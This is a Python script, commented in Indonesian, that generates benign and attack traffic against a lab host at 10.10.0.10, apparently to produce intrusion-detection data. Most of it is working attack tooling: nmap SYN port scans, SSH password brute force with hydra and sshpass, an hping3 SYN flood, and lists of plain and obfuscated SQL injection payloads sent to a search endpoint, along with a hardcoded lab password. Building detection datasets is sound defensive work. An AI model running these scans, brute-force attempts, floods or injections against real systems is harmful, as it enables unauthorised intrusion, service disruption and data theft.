"""Generator trafik benign & serangan. Hanya menargetkan 10.10.0.10 (lab)."""
import argparse, random, subprocess, time, urllib.request, urllib.parse, concurrent.futures as cf
T = "10.10.0.10"
WORDS = ["item1","laptop","kopi","buku","select a plan","union station","o'brien","order by date","drop shipping","1+1=2","kursi & meja","a"*60,"harga <= 100","table lamp"]
def get(q, path="/search"):
    try: urllib.request.urlopen(f"http://{T}{path}?q={urllib.parse.quote(q)}", timeout=3).read()
    except Exception: pass
def sh(c, t=120):
    try: subprocess.run(c, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=t)
    except subprocess.TimeoutExpired: pass
def ssh(pw): sh(f"sshpass -p '{pw}' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o NumberOfPasswordPrompts=1 labuser@{T} 'uptime; head -c {random.randint(100,20000)} /dev/zero'", 15)
def benign(sec, r):
    end = time.time()+sec
    while time.time() < end:
        x = r.random()
        if x < .62: get(r.choice(WORDS) + r.choice(["", " 2", " baru"]))
        elif x < .74:                      # burst halaman dengan banyak aset
            with cf.ThreadPoolExecutor(6) as p: list(p.map(get, r.choices(WORDS, k=r.randint(5,20))))
        elif x < .86: ssh("S3cure!Lab")
        elif x < .89: ssh("salahketik")    # pengguna sah salah password
        elif x < .95: sh(f"nc -z -w1 {T} {r.choice([22,80,443,8080])}")  # health check
        else: sh(f"ping -c2 -i0.2 {T}")
        time.sleep(r.expovariate(3))
def portscan(sec, r, slow):
    if slow: sh(f"nmap -sS -Pn -n --scan-delay 2s --max-retries 0 -p {','.join(map(str,r.sample(range(1,1025),int(sec/2))))} {T}", sec+10)
    else:
        a = r.randint(1,400); sh(f"nmap -sS -Pn -n -T4 -p {a}-{a+r.randint(300,800)} {T}")
def bruteforce(sec, r, slow):
    pw = [f"pass{r.randint(0,10**6)}" for _ in range(400)]
    if slow:
        end = time.time()+sec
        while time.time() < end: ssh(r.choice(pw)); time.sleep(r.uniform(5,8))
    else:
        open("/tmp/wl.txt","w").write("\n".join(pw))
        sh(f"timeout {sec} hydra -I -l labuser -P /tmp/wl.txt -t {r.randint(4,8)} ssh://{T}", sec+10)
def dos(sec, r, slow):
    iv = 200000 if slow else r.choice([2000,3000,5000])
    sh(f"timeout {sec} hping3 -S -p 80 -i u{iv} {T}", sec+5)
PLAIN = ["' OR '1'='1","' OR 1=1--","1' UNION SELECT null,null--","' UNION SELECT id,name FROM p--","'; DROP TABLE x;--","' AND SLEEP(2)--","admin'--","' ORDER BY 5--","') OR ('a'='a","' AND 1=CONVERT(int,@@version)--"]
OBF = ["'/**/oR/**/2>1#","'%09UnIoN%09aLl%09SeLeCt%091,2#","'||'a'='a","-1'/*!50000UNION*//*!50000SELECT*/1,2-- -","' oR 'x' LIKE 'x","'+AND+ascii(substr((select+name+from+p+limit+1),1,1))>64--+"]
def sqli(sec, r, slow):
    end = time.time()+sec
    while time.time() < end:
        get((r.choice(["","1","item","kopi"]) + r.choice(OBF if slow else PLAIN)))
        time.sleep(r.uniform(2,4) if slow else r.uniform(.1,.6))
if __name__ == "__main__":
    a = argparse.ArgumentParser(); a.add_argument("kind"); a.add_argument("--sec", type=float, default=15)
    a.add_argument("--seed", type=int, default=0); a.add_argument("--slow", action="store_true"); A = a.parse_args()
    r = random.Random(A.seed)
    benign(A.sec, r) if A.kind == "benign" else globals()[A.kind](A.sec, r, A.slow)
